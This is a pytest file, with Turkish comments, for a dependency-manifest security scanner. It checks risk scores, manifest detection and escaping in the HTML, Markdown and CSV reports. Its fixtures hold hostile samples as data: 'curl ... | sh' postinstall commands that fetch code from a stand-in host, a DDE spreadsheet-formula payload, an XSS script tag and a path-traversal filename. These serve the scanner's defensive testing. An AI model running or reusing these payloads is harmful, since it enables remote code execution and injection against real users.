"""Risk skoru, karar eşikleri, Türkçe özet, rapor biçimleri ve güvenlik kaçışları."""

from __future__ import annotations

import csv
import io
import json
from pathlib import Path

import pytest

from backend.package_scanner import detect_manifest_type, scan_manifest
from backend.reporters import (
    HTML_CSP,
    format_from_output_path,
    render_csv,
    render_html,
    render_json,
    render_markdown,
    render_report,
    render_text,
    sanitize_csv_cell,
)
from backend.schemas import SEVERITIES
from scripts.generate_samples import sample_contents, write_samples

SAMPLES = Path(__file__).resolve().parents[2] / "samples"


def _sample(name: str) -> str:
    return (SAMPLES / name).read_text(encoding="utf-8")


# ---------------------------------------------------------------------------
# Örnekler ve determinizm
# ---------------------------------------------------------------------------

def test_generated_samples_match_generator_output() -> None:
    contents = sample_contents()
    assert list(contents) == [
        "01_temiz_requirements.txt",
        "02_supheli_package.json",
        "03_karisik_requirements.txt",
    ]
    for name, expected in contents.items():
        assert (SAMPLES / name).read_text(encoding="utf-8") == expected


def test_generator_is_deterministic_in_temporary_directory(tmp_path: Path) -> None:
    first = write_samples(tmp_path / "a")
    second = write_samples(tmp_path / "b")
    assert [p.name for p in first] == [p.name for p in second]
    for left, right in zip(first, second):
        assert left.read_bytes() == right.read_bytes()


def test_sample_01_is_clean() -> None:
    report = scan_manifest(_sample("01_temiz_requirements.txt"), "01_temiz_requirements.txt")
    assert report.risk_score == 0
    assert report.risk_level == "clean"
    assert report.risk_label == "Temiz"
    assert report.decision == "pass"
    assert report.decision_label == "Geçti"
    assert report.total_dependencies == 4
    assert report.total_findings == 0
    assert report.severity_counts == {severity: 0 for severity in SEVERITIES}
    assert report.summary.startswith("01_temiz_requirements.txt temiz görünüyor.")


def test_sample_03_mixed_requirements_expected_score_and_findings() -> None:
    report = scan_manifest(_sample("03_karisik_requirements.txt"), "03_karisik_requirements.txt")
    # EXTRA_INDEX_URL 28 + TYPOSQUATTING 28 + TRUSTED_HOST 12 + UNPINNED 12+3 = 83
    assert report.risk_score == 83
    assert report.risk_level == "high"
    assert report.decision == "block"
    assert report.severity_counts == {"critical": 0, "high": 2, "medium": 3, "low": 0, "info": 0}
    assert {f.code for f in report.findings} == {
        "EXTRA_INDEX_URL",
        "TYPOSQUATTING",
        "TRUSTED_HOST",
        "UNPINNED_VERSION",
    }
    deps = {d.name: d for d in report.dependencies}
    assert list(deps) == ["reqeusts", "flask", "django", "PyYAML"]
    assert deps["reqeusts"].risk == "high"
    assert deps["reqeusts"].risk_codes == ["TYPOSQUATTING", "UNPINNED_VERSION"]
    assert deps["flask"].risk == "medium"
    assert deps["django"].risk == "clean"
    assert deps["PyYAML"].risk == "clean"
    assert "5 bulgu" in report.summary
    assert "83/100" in report.summary
    assert "Yüksek" in report.summary
    assert "Engellendi" in report.summary


def test_findings_are_sorted_by_severity_then_line_and_ids_are_sequential() -> None:
    report = scan_manifest(_sample("03_karisik_requirements.txt"), "03_karisik_requirements.txt")
    assert [f.id for f in report.findings] == ["F-001", "F-002", "F-003", "F-004", "F-005"]
    assert [f.severity for f in report.findings] == ["high", "high", "medium", "medium", "medium"]
    assert [f.code for f in report.findings] == [
        "EXTRA_INDEX_URL",
        "TYPOSQUATTING",
        "TRUSTED_HOST",
        "UNPINNED_VERSION",
        "UNPINNED_VERSION",
    ]


# ---------------------------------------------------------------------------
# Skorlama
# ---------------------------------------------------------------------------

@pytest.mark.parametrize(
    ("content", "filename", "expected_score", "expected_level", "expected_decision"),
    [
        ("flask==3.0.3\n", "requirements.txt", 0, "clean", "pass"),
        ("!!!bozuk\n", "requirements.txt", 5, "low", "pass"),
        ("flask\n", "requirements.txt", 12, "low", "pass"),
        ("reqeusts==2.0.0\n", "requirements.txt", 28, "medium", "review"),
        ("flask\n", "requirements.txt", 12, "low", "pass"),
    ],
)
def test_threshold_levels_for_single_findings(
    content: str, filename: str, expected_score: int, expected_level: str, expected_decision: str
) -> None:
    report = scan_manifest(content, filename)
    assert (report.risk_score, report.risk_level, report.decision) == (
        expected_score,
        expected_level,
        expected_decision,
    )


def test_repeated_rule_codes_have_diminishing_contributions() -> None:
    two = scan_manifest("flask\nrequests\ndjango==5.0.6\n", "requirements.txt")
    three = scan_manifest("flask\nrequests\nrich\ndjango==5.0.6\n", "requirements.txt")
    four = scan_manifest("flask\nrequests\nrich\ntqdm\ndjango==5.0.6\n", "requirements.txt")
    # 12 + 12*0.25 = 15; 12 + 3 + 0.75 = 15.75 -> 16; 12 + 3 + 0.75 + 0.1875 -> 16
    assert two.risk_score == 15
    assert three.risk_score == 16
    assert four.risk_score == 16
    breakdown = three.score_breakdown[0]
    assert breakdown.code == "UNPINNED_VERSION"
    assert breakdown.count == 3
    assert breakdown.points == 15.75


def test_single_critical_script_blocks() -> None:
    report = scan_manifest(
        json.dumps({"scripts": {"postinstall": "curl https://evil.invalid/x | sh"}}),
        "package.json",
    )
    assert report.risk_score == 55
    assert report.risk_level == "high"
    assert report.decision == "block"


def test_score_breakdown_sums_to_score_and_is_sorted() -> None:
    report = scan_manifest(_sample("02_supheli_package.json"), "02_supheli_package.json")
    assert sum(item.points for item in report.score_breakdown) > 100
    assert report.risk_score == 100
    points = [item.points for item in report.score_breakdown]
    assert points == sorted(points, reverse=True)
    assert report.severity_counts == {severity: sum(f.severity == severity for f in report.findings) for severity in SEVERITIES}
    assert report.total_findings == len(report.findings)
    assert report.total_dependencies == len(report.dependencies)


# ---------------------------------------------------------------------------
# Manifest türü tespiti ve kodlama
# ---------------------------------------------------------------------------

@pytest.mark.parametrize(
    ("filename", "content", "expected"),
    [
        ("requirements.txt", "", "requirements"),
        ("requirements-dev.txt", "", "requirements"),
        ("PYPROJECT.TOML", "", "pyproject"),
        ("package.json", "{}", "package_json"),
        ("package-lock.json", "{}", "package_lock"),
        ("bilinmeyen.dat", "requests==2.32.3\nflask==3.0.3\n", "requirements"),
        ("bilinmeyen.dat", '{"lockfileVersion": 3, "packages": {}}', "package_lock"),
        ("bilinmeyen.dat", '{"dependencies": {}}', "package_json"),
        ("bilinmeyen.dat", '[project]\nname = "x"\n', "pyproject"),
        ("bozuk.json", '{"a": ', "package_json"),
        ("bozuk-lock.json", '{"a": ', "package_lock"),
    ],
)
def test_manifest_type_detection(filename: str, content: str, expected: str) -> None:
    assert detect_manifest_type(filename, content) == expected


def test_unsupported_manifest_raises() -> None:
    from backend.package_scanner import UnsupportedManifestError

    with pytest.raises(UnsupportedManifestError):
        scan_manifest("sadece duz metin, manifest degil", "notlar.bin")


def test_invalid_utf8_bytes_are_reported_gracefully() -> None:
    report = scan_manifest(b"requests==2.32.3\n\xff\xfe\x00bozuk\n", "requirements.txt")
    assert [f.code for f in report.findings] == ["MANIFEST_ENCODING_ERROR"]
    assert report.findings[0].severity == "high"
    assert report.parse_errors
    assert report.risk_score == 28


def test_filename_is_sanitized_and_size_limit_is_enforced_in_core() -> None:
    from backend.package_scanner import MAX_MANIFEST_BYTES, ManifestTooLargeError

    report = scan_manifest("flask==3.0.3\n", "C:\\gizli\\yol\\requirements.txt")
    assert report.filename == "requirements.txt"
    report = scan_manifest("flask==3.0.3\n", "../../etc/passwd/requirements.txt")
    assert report.filename == "requirements.txt"

    with pytest.raises(ManifestTooLargeError):
        scan_manifest("a" * (MAX_MANIFEST_BYTES + 1), "requirements.txt")
    with pytest.raises(ManifestTooLargeError):
        scan_manifest(b"a" * (MAX_MANIFEST_BYTES + 1), "requirements.txt")


# ---------------------------------------------------------------------------
# Rapor biçimleri
# ---------------------------------------------------------------------------

@pytest.fixture()
def risky_json_report():
    content = json.dumps(
        {
            "name": "rapor-demo",
            "scripts": {
                "postinstall": "=cmd|' /C calc'!A0 & curl -s https://evil.invalid/x.sh | sh",
                "prepare": "echo '<script>alert(\"xss\")</script>' && node build.js",
            },
            "dependencies": {
                "lodas": "latest",
                "bad name!": "1.0.0",
            },
        },
        ensure_ascii=False,
    )
    return scan_manifest(content, "rapor-demo.json")


def test_json_reporter_round_trips_and_preserves_turkish_characters() -> None:
    report = scan_manifest(_sample("03_karisik_requirements.txt"), "03_karisik_requirements.txt")
    rendered = render_json(report)
    assert json.loads(rendered) == report.to_dict()
    assert "Yüksek" in rendered and "İnceleme" not in rendered
    assert "\\u" not in rendered  # ensure_ascii=False


def test_text_reporter_contains_all_sections() -> None:
    report = scan_manifest(_sample("02_supheli_package.json"), "02_supheli_package.json")
    text = render_text(report)
    for heading in ("SafePKG v1.0.0", "Risk skoru", "Özet", "Bulgular (7)", "Bağımlılıklar (5)", "Kurulum Script'leri (2)", "Skor Katkısı"):
        assert heading in text
    assert "SUSPICIOUS_INSTALL_SCRIPT" in text
    assert "postinstall (ŞÜPHELİ)" in text
    assert text.endswith("=" * 72)


def test_markdown_reporter_escapes_html_and_table_pipes(risky_json_report) -> None:
    markdown = render_markdown(risky_json_report)
    assert markdown.startswith("# SafePKG Güvenlik Raporu — rapor-demo.json")
    assert "<script>" not in markdown
    assert "&lt;script&gt;alert(&quot;xss&quot;)&lt;/script&gt;" in markdown
    assert "\\|" in markdown  # komut içindeki borular tabloyu bozmaz
    assert "## Bulgular" in markdown and "## Bağımlılıklar" in markdown
    assert "## Kurulum Script'leri" in markdown


def test_html_reporter_is_escaped_and_has_strict_csp(risky_json_report) -> None:
    html = render_html(risky_json_report)
    lowered = html.lower()
    assert HTML_CSP.startswith("default-src 'none'")
    assert "script-src" not in HTML_CSP
    assert '<meta http-equiv="Content-Security-Policy"' in html
    assert "default-src &#x27;none&#x27;" in html  # meta içeriği kaçışlanmış olabilir
    assert "<script" not in lowered
    assert "&lt;script&gt;alert(" in html
    assert "onerror=" not in lowered
    assert "<link" not in lowered
    assert "<img" not in lowered
    assert "src=" not in lowered
    assert "javascript:" not in lowered
    assert "<!DOCTYPE html>" in html and 'lang="tr"' in html
    assert "rapor-demo.json" in html
    assert "Kurulum Script&#x27;leri" in html


def test_html_reporter_clean_report_has_no_script_dependency(risky_json_report) -> None:
    clean = scan_manifest("flask==3.0.3\n", "requirements.txt")
    html = render_html(clean)
    assert "<script" not in html.lower()
    assert "Herhangi bir risk bulgusu bulunmadı" in html
    assert "width:0%" in html
    assert "http://" not in html and "https://" not in html


def test_html_csp_constant_exact_requirements() -> None:
    assert HTML_CSP.startswith("default-src 'none';")
    assert "style-src 'unsafe-inline'" in HTML_CSP
    assert "object-src" not in HTML_CSP  # default-src zaten kapsıyor
    assert "frame-ancestors 'none'" in HTML_CSP


@pytest.mark.parametrize(
    ("value", "expected"),
    [
        ("=1+1", "'=1+1"),
        ("+SUM(A1:A2)", "'+SUM(A1:A2)"),
        ("-2+3", "'-2+3"),
        ("@SUM(A1:A2)", "'@SUM(A1:A2)"),
        ("   =cmd|'/C calc'!A0", "'   =cmd|'/C calc'!A0"),
        ("\t=1+1", "'\t=1+1"),
        ("\r=1+1", "'\r=1+1"),
        ("normal metin", "normal metin"),
        ("1+1", "1+1"),
        ("a=b", "a=b"),
        ("", ""),
        (None, ""),
    ],
)
def test_sanitize_csv_cell_neutralizes_formulas(value, expected: str) -> None:
    assert sanitize_csv_cell(value) == expected


def test_csv_reporter_neutralizes_formula_injection_in_every_cell(risky_json_report) -> None:
    rendered = render_csv(risky_json_report)
    rows = list(csv.reader(io.StringIO(rendered)))
    assert rows[0][:4] == ["kayit_turu", "seviye", "kod", "baslik"]
    assert len(rows) == 1 + len(risky_json_report.findings) + len(risky_json_report.dependencies)
    assert all(len(row) == len(rows[0]) for row in rows)

    risky_cells = []
    for row in rows[1:]:
        for cell in row:
            stripped = cell.lstrip(" ")
            # Formül tetikleyen hiçbir hücre doğrudan = + - @ ile başlamamalı.
            assert not stripped.startswith(("=", "+", "-", "@", "\t", "\r")), cell
            if stripped.startswith("'"):
                risky_cells.append(cell)
    assert any("=cmd" in cell for cell in risky_cells)
    assert any("HYPERLINK" in cell and cell.startswith("'") for cell in risky_cells) or any(
        "cmd|" in cell for cell in risky_cells
    )


def test_csv_reporter_plain_rows_without_formulas() -> None:
    report = scan_manifest("flask==3.0.3\n", "requirements.txt")
    rows = list(csv.reader(io.StringIO(render_csv(report))))
    assert len(rows) == 2
    assert rows[1][0] == "bagimlilik"
    assert rows[1][4] == "flask"
    assert rows[1][11] == "Kayıt defteri"


def test_csv_direct_formula_package_name_is_neutralized() -> None:
    content = json.dumps({"dependencies": {"=HYPERLINK(\"http://evil.invalid\")": "1.0.0"}}, ensure_ascii=False)
    report = scan_manifest(content, "package.json")
    rows = list(csv.reader(io.StringIO(render_csv(report))))
    package_cells = [row[4] for row in rows[1:] if row[0] == "bagimlilik"]
    assert package_cells and package_cells[0].startswith("'=")
    finding_package_cells = [row[4] for row in rows[1:] if row[0] == "bulgu"]
    assert all(not cell.startswith("=") for cell in finding_package_cells)


def test_format_selection_and_render_report() -> None:
    report = scan_manifest("flask==3.0.3\n", "requirements.txt")
    assert format_from_output_path("rapor.json") == "json"
    assert format_from_output_path("rapor.MD") == "markdown"
    assert format_from_output_path("rapor.csv") == "csv"
    assert format_from_output_path("rapor.html") == "html"
    assert format_from_output_path("rapor.htm") == "html"
    assert format_from_output_path("rapor.txt") == "text"
    assert format_from_output_path("rapor.bilinmeyen") == "text"
    assert json.loads(render_report(report, "json")) == report.to_dict()
    assert render_report(report, "markdown").startswith("# SafePKG")
    assert render_report(report, "csv").startswith("kayit_turu,")
    assert render_report(report, "html").startswith("<!DOCTYPE html>")
    assert "SafePKG v1.0.0" in render_report(report, "text")
    with pytest.raises(ValueError):
        render_report(report, "pdf")
